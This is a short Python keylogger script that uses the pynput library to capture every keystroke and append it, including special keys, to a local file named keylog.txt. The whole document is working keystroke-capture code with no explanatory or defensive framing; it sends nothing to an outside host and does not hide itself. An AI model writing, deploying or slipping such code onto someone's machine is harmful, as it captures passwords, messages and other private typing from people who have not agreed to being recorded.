from pynput import keyboard

# File where keys will be saved
log_file = "keylog.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(key.char)
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(" [" + str(key) + "] ")

# Start listening to keyboard
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()